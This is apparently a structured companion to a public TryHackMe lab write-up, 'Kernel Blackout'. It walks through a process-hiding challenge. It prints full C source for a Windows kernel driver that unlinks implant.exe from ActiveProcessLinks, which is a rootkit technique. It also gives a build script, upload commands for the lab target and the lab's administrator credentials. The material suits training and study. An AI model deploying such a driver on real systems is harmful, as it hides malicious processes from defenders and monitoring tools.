# Kernel Blackout

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E1282D0E8EA88B9B`
> Repository: Elyasuuuuu/write-up
> Original path: TryHackMe/Kernel Blackout.md
> Source: https://github.com/Elyasuuuuu/write-up/blob/601933df3314a85d7fd873102befe0d8d300a458/TryHackMe/Kernel%20Blackout.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `file_upload`
**Platform:** TryHackMe
**Difficulty:** 

## Description

Blue pill: trust user-mode APIs. Red pill: manipulate kernel structures directly. You get two Windows instances in a dedicated lab: Objectives: Connect with the Blackout VPN profile (not Premium/KoTH) RDP (or remote build) on MalwareDev Write a driver that unlinks implant.exe from ActiveProcessLinks Upload blackout.sys to the Target web UI Confirm the implant disappears from the process list and retrieve the flag Important: Killing implant.exe does not award the flag. The process must stay running but hidden.

## Concept

Blue pill: trust user-mode APIs. Red pill: manipulate kernel structures directly. You get two Windows instances in a dedicated lab: Objectives: Connect with the Blackout VPN profile (not Premium/KoTH) RDP (or remote build) on MalwareDev Write a driver that unlinks implant.exe from ActiveProcessLinks Upload blackout.sys to the Target web UI Confirm the implant disappears from the process list and retrieve the flag Important: Killing implant.exe does not award the flag. The process must stay running but hidden.

## Objective

Reproduce the documented solution for Kernel Blackout and recover the flag.

## Prerequisites

- MalwareDev credentials: This room uses its own OpenVPN config (*-blackout-*.ovpn). Other THM VPNs (Premium 10.129.x, KoTH 10.10.x) will not route {target_ip}/24. Use --interface tun1 with curl if your machine has multiple VPN tunnels active.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Prerequisites
- VPN setup
- Web interfaces
- Logic

## Tools

curl, file, smbclient, impacket

## Phases

### analysis: Prerequisites

MalwareDev credentials:

**Expected:** User: Administrator
Pass: KernelKernel2323

### analysis: VPN setup

This room uses its own OpenVPN config (*-blackout-*.ovpn). Other THM VPNs (Premium 10.129.x, KoTH 10.10.x) will not route {target_ip}/24. Use --interface tun1 with curl if your machine has multiple VPN tunnels active.

```bash
# Stop other VPNs first
sudo kill $(cat /tmp/thm-premium-vpn.pid 2>/dev/null) $(cat /tmp/koth-vpn.pid 2>/dev/null) 2>/dev/null

sudo openvpn --config ~/path/to/Elyasuuuuu-blackout-*.ovpn \
  --disable-dco --daemon --log /tmp/blackout-vpn.log --writepid /tmp/blackout-vpn.pid

# Verify — expect {target_ip}/24 via tun1 (interface name may vary)
ip route | grep 10.200
ping -c 2 {target_ip}
```

### analysis: Web interfaces

Both hosts serve a React SPA on port 80. The backend API lives on port 8000: Before deployment: You should see implant.exe with "has_implant": true.

```bash
curl --interface tun1 http://{target_ip}:8000/api/processes
```

### analysis: Logic

1. Walk the ActiveProcessLinks list starting from the current process context. 2. Compare ImageFileName at offset 0x450 to implant.exe. 3. On match, rewire neighbors: prev->Flink = next next->Blink = prev 4. Point the target's own Flink/Blink to itself (avoids BSOD if the kernel revisits the node). Reference source (hide.c): Alternative approach: start from PsInitialSystemProcess and loop with a safety counter (also works in writeups).

```c
#include 

#define OFFSET_ACTIVE_LINKS 0x2e8
#define OFFSET_IMAGE_NAME   0x450

void HideProcess(char* processName) {
    PEPROCESS startProcess = PsGetCurrentProcess();
    PEPROCESS currentProcess = startProcess;

    do {
        PSTR name = (PSTR)((PUCHAR)currentProcess + OFFSET_IMAGE_NAME);

        if (strstr(name, processName)) {
            PLIST_ENTRY listEntry = (PLIST_ENTRY)((PUCHAR)currentProcess + OFFSET_ACTIVE_LINKS);

            if (listEntry->Flink != NULL && listEntry->Blink != NULL) {
                listEntry->Blink->Flink = listEntry->Flink;
                listEntry->Flink->Blink = listEntry->Blink;
                listEntry->Flink = listEntry;
                listEntry->Blink = listEntry;
            }
            return;
        }

        PLIST_ENTRY nextLink = (PLIST_ENTRY)((PUCHAR)currentProcess + OFFSET_ACTIVE_LINKS);
        currentProcess = (PEPROCESS)((PUCHAR)nextLink->Flink - OFFSET_ACTIVE_LINKS);

    } while (currentProcess != startProcess);
}

NTSTATUS DriverEntry(PDRIVER_OBJECT DriverObject, PUNICODE_STRING RegistryPath) {
    UNREFERENCED_PARAMETER(DriverObject);
    UNREFERENCED_PARAMETER(RegistryPath);
    HideProcess("implant.exe");
    return STATUS_SUCCESS;
}
```

### analysis: Option A — RDP (recommended)

1. Copy hide.c to the Desktop (or write it in VS Code, pre-installed). 2. Open x64 Native Tools Command Prompt for VS 2022 (Start Menu shortcut). 3. Run the build script.

```bash
rdesktop -u Administrator -p 'KernelKernel2323' {target_ip}
```

### analysis: Build script (`kbuild.bat`)

Gotcha: MalwareDev ships Visual Studio Build Tools 2022, not the Community edition. The vcvars64.bat path is: Output: blackout.sys (~3–4 KB).

Documented artifact:
@echo off
call "C:\Program Files (x86)\Microsoft Visual Studio\2022\BuildTools\VC\Auxiliary\Build\vcvars64.bat"
cl.exe /D_AMD64_ /I"C:\Program Files (x86)\Windows Kits\10\Include\10.0.19041.0\km" /c hide.c
link.exe /DRIVER /RELEASE /SUBSYSTEM:NATIVE /ENTRY:DriverEntry hide.obj ntoskrnl.lib /LIBPATH:"C:\Program Files (x86)\Windows Kits\10\Lib\10.0.19041.0\km\x64" /OUT:blackout.sys

**Expected:** C:\Program Files (x86)\Microsoft Visual Studio\2022\BuildTools\VC\Auxiliary\Build\vcvars64.bat

### analysis: Build script (`kbuild.bat`) (command 2)

Gotcha: MalwareDev ships Visual Studio Build Tools 2022, not the Community edition. The vcvars64.bat path is: Output: blackout.sys (~3–4 KB).

```bash
cd C:\Users\Administrator\Desktop
kbuild.bat
```

**Expected:** C:\Program Files (x86)\Microsoft Visual Studio\2022\BuildTools\VC\Auxiliary\Build\vcvars64.bat

### analysis: Via curl (from Linux)

Expected JSON response includes driver name, size, and SHA-256 hash.

```bash
curl --interface tun1 -X POST -F "file=@blackout.sys" \
  http://{target_ip}:8000/api/upload
```

### analysis: Stage 4 — Verification

Refresh the Target page or query the API: Success indicators: The implant is still running in kernel space — only userland enumeration is blinded.

```bash
curl --interface tun1 http://{target_ip}:8000/api/processes
```

## Lessons Learned

- DKOM is the classic process-hiding primitive — unlink ActiveProcessLinks, process keeps running.
- Offsets are build-specific — always derive from WinDbg/dt nt!_EPROCESS on the target OS.
- Kernel mistakes = BSOD — redirect unlinked node's pointers to itself.
- Userland APIs lie after DKOM — Task Manager, WMI, and custom APIs that walk ActiveProcessLinks miss the process.
- Lab VPN isolation — dedicated Blackout profile; do not mix with other THM networks.

## Source

- Repository: `Elyasuuuuu/write-up`
- Path: `TryHackMe/Kernel Blackout.md`
- Commit: `601933df3314a85d7fd873102befe0d8d300a458`
- URL: https://github.com/Elyasuuuuu/write-up/blob/601933df3314a85d7fd873102befe0d8d300a458/TryHackMe/Kernel%20Blackout.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
